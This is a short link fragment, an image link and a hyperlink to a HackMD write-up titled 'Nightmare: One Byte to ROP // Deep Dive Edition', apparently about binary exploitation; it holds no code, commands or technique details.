[4](/images/0b8b9e4ee48d9b43434a7b6e15b729dd.png) [Nightmare: One Byte to ROP // Deep Dive Edition](https://hackmd.io/@pepsipu/ry-SK44pt#Leakless-Address-Call-Primitive-with-SYMTAB-and-STRTAB-Overwrites)
